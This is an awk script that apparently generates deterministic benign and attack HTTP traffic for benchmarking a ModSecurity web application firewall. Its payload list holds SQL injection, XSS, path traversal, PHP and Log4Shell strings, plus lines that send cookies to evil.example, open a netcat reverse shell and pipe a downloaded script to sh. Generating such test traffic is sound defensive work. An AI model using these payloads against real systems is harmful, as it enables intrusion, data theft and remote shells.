# bench/consumers/modsecurity/genreq.awk: writes `n` requests for
# driver.c to stdout (awk -v kind=benign|attacks -v n=N). One per line:
# METHOD, URI, User-Agent, Content-Type and body, separated by tabs.
# `benign` is shop traffic: product pages, searches, API reads, logins,
# comments and JSON carts. `attacks` is the same traffic with one argument
# replaced by an injection payload (SQL, XSS, path traversal, remote
# file, shell, PHP and Java), some from scanner User-Agents. The generator
# is grep/genlog.awk's Park-Miller LCG with a fixed seed, so the bytes are
# the same on every machine.
function rnd(k) { seed = (seed * 16807) % 2147483647; return seed % k }
function pick(a, k) { return a[1 + rnd(k)] }
# enc S: S percent-encoded, as a form or query value.
function enc(s,   i, c, o) {
  o = ""
  for (i = 1; i <= length(s); i++) {
    c = substr(s, i, 1)
    if (c ~ /[A-Za-z0-9._~-]/) o = o c
    else if (c == " ") o = o "+"
    else o = o sprintf("%%%02X", ord[c])
  }
  return o
}
function words(k,   i, o) {
  o = pick(word, nw)
  for (i = 2; i <= k; i++) o = o " " pick(word, nw)
  return o
}
# req V: one request, with V (already a plain value) as the value under
# attack, or a benign value when V is "".
function req(v,   t, id, ua) {
  t = rnd(6)
  id = 1000 + rnd(90000)
  ua = (kind == "attacks" && rnd(5) == 0) ? pick(scanner, nsc) : pick(browser, nbr)
  if (t == 0)
    return "GET\t/shop/products/" pick(slug, nsl) "-" id ".html?ref=" \
      enc(v != "" ? v : pick(word, nw)) "&utm_source=newsletter\t" ua "\t\t"
  if (t == 1)
    return "GET\t/search?q=" enc(v != "" ? v : words(1 + rnd(4))) "&page=" \
      (1 + rnd(20)) "&sort=price_asc\t" ua "\t\t"
  if (t == 2)
    return "GET\t/api/v1/users/" id "/orders?limit=20&offset=" (20 * rnd(10)) \
      "&fields=" enc(v != "" ? v : "id,total,status") "\t" ua "\t\t"
  if (t == 3)
    return "POST\t/account/login\t" ua "\tapplication/x-www-form-urlencoded\t" \
      "username=" enc(v != "" ? v : pick(user, nu)) "&password=" \
      enc(pick(word, nw) id "!") "&remember=1"
  if (t == 4)
    return "POST\t/blog/" id "/comments\t" ua "\tapplication/x-www-form-urlencoded\t" \
      "author=" pick(user, nu) "&email=" pick(user, nu) "%40example.com&comment=" \
      enc(v != "" ? v : "Thanks, " words(6 + rnd(12)) ". Will try it again (v" rnd(9) ".0)!")
  return "POST\t/api/v1/cart\t" ua "\tapplication/json\t" \
    "{\"items\":[{\"sku\":\"" pick(slug, nsl) "-" id "\",\"qty\":" (1 + rnd(5)) \
    "}],\"coupon\":\"" (v != "" ? jesc(v) : "SAVE" rnd(50)) "\"}"
}
function jesc(s) { gsub(/\\/, "\\\\", s); gsub(/"/, "\\\"", s); return s }
BEGIN {
  seed = 20261118
  for (i = 32; i < 127; i++) ord[sprintf("%c", i)] = i
  nw = split("blue red garden tools lamp desk chair kettle coffee filter " \
    "running shoes size large small cotton shirt gift card warranty " \
    "delivery order great quality price fast works well recommend " \
    "the a and with for my new old best", word, " ")
  nsl = split("blue-widget steel-kettle oak-desk led-lamp trail-shoe wool-sock " \
    "garden-hose pour-over-kit", slug, " ")
  nu = split("alice bob carol dave erin frank grace heidi", user, " ")
  nbr = split("Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36|" \
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_5) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.5 Safari/605.1.15|" \
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:131.0) Gecko/20100101 Firefox/131.0|" \
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_5 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Mobile/15E148", browser, "|")
  nsc = split("sqlmap/1.8.4#stable (https://sqlmap.org)|Nikto/2.5.0|" \
    "Mozilla/5.0 (compatible; Nmap Scripting Engine; https://nmap.org/book/nse.html)|" \
    "masscan/1.3 (https://github.com/robertdavidgraham/masscan)", scanner, "|")
  # The attack payloads, one per line.
  np = split("' OR '1'='1\n" \
    "1 UNION SELECT username,password FROM users--\n" \
    "1' AND SLEEP(5)#\n" \
    "admin'--\n" \
    "1;DROP TABLE users\n" \
    "' or 1=1 limit 1 -- -+\n" \
    "1 AND (SELECT 1 FROM (SELECT COUNT(*),CONCAT(version(),FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)\n" \
    "<script>alert(document.cookie)</script>\n" \
    "<img src=x onerror=alert(1)>\n" \
    "javascript:alert(1)\n" \
    "<svg/onload=fetch('//evil.example/'+document.cookie)>\n" \
    "\"><iframe src=//evil.example>\n" \
    "../../../../etc/passwd\n" \
    "..%2f..%2f..%2fetc%2fshadow\n" \
    "/proc/self/environ\n" \
    "http://evil.example/shell.txt?\n" \
    ";cat /etc/passwd\n" \
    "| nc -e /bin/sh 203.0.113.5 4444\n" \
    "$(curl http://evil.example/x.sh|sh)\n" \
    "`id`\n" \
    "<?php system($_GET['c']); ?>\n" \
    "php://filter/convert.base64-encode/resource=index.php\n" \
    "${jndi:ldap://evil.example/a}\n" \
    "class.module.classLoader.resources.context.parent.pipeline.first.pattern=x\n", pay, "\n")
  np--
  for (r = 0; r < n; r++)
    print req(kind == "attacks" ? pay[1 + rnd(np)] : "")
}
